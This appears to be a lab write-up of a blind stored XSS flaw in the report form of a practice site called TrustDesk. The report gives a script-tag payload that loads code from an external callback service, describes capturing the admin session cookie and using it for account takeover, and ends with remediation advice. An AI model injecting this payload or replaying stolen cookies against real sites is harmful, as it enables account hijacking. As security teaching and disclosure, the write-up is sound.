## Blind XSS - TrustDesk Safety & Trust Center

## Description
**Affected URL:** `https://trustdesk.pwnedbox.site/`

A blind stored Cross-Site Scripting (XSS) vulnerability exists in the "Make a Report" feature of the application. User input submitted through the report fields is stored server-side without sanitization and rendered back unencoded when an administrator views the submitted report in the admin panel. Because the attacker cannot directly observe the execution (it only fires in a privileged user's browser), an out-of-band XSS callback service was used to confirm execution, and the captured session cookie demonstrates full account takeover.

This is a security issue because the injected script is persisted in the report data and executes in the administrator's browser context, with the administrator's session privileges, when the report is viewed, without the attacker needing visibility into the admin panel.

## Steps to Reproduce
1. Open `https://trustdesk.pwnedbox.site/` and navigate to the "Make a Report" option.
2. Enter the payload `'"><script src=https://xss.report/c/navi></script>` into all available fields of the report submission form and submit.
3. Log in to the lab's admin page.
4. Open the submitted report and inspect the page source code.
5. Observe that the stored payload executes in the administrator's browser, loading the external script from the XSS callback domain.
6. Check the XSS callback dashboard (xss.report) and confirm that a callback was captured, including the administrator's session cookie.
7. Use the captured session cookie to authenticate as the administrator, confirming full account takeover.

## POC

Step 1: Submit the report form with payload `'"><script src=https://xss.report/c/navi></script>` in all available fields.

<img width="958" height="446" alt="image" src="https://github.com/user-attachments/assets/243f00f8-dd00-49d9-8276-f158a9c01950" />

Step 2: Log in to the admin panel, open the submitted report, and inspect the source code.

<img width="957" height="513" alt="image" src="https://github.com/user-attachments/assets/6d285069-de5d-4416-93ff-a4d698ffe9e3" />

<img width="959" height="374" alt="image" src="https://github.com/user-attachments/assets/ea6f4ea0-935b-4143-9987-8925c09b0f65" />

Step 3: Check the XSS callback dashboard for the captured request and session cookie.

<img width="719" height="512" alt="image" src="https://github.com/user-attachments/assets/f4efe4f2-9d28-437d-a065-9f468c89baf7" />

Use the captured cookie to access the admin account.

**Result:** The unsanitized payload is stored server-side and executes when viewed by the administrator, loading the external script, capturing the admin's session cookie, and allowing full admin account takeover using that cookie, confirming blind stored XSS.

## Impact
1. Attacker-controlled script executes in the administrator's browser session.
2. Admin session cookie is captured, enabling full account takeover.
3. Attacker gains complete control of the administrator's account and privileges.
4. Attacker gains visibility into privileged admin panel content/actions via the callback.
5. The attacker can pivot to further attacks using the compromised admin session.

## Remediation
1. Apply output encoding to all report fields wherever they are rendered, especially in the admin panel.
2. Sanitize and validate input server-side before storing it, rejecting HTML/script content.
3. Set `HttpOnly`, `Secure`, and `SameSite` flags on session cookies to prevent cookie theft via XSS.
4. Enforce a strict CSP to block loading of external scripts and inline script execution.
5. Treat all user-submitted content as untrusted, including in internal/admin-only views.
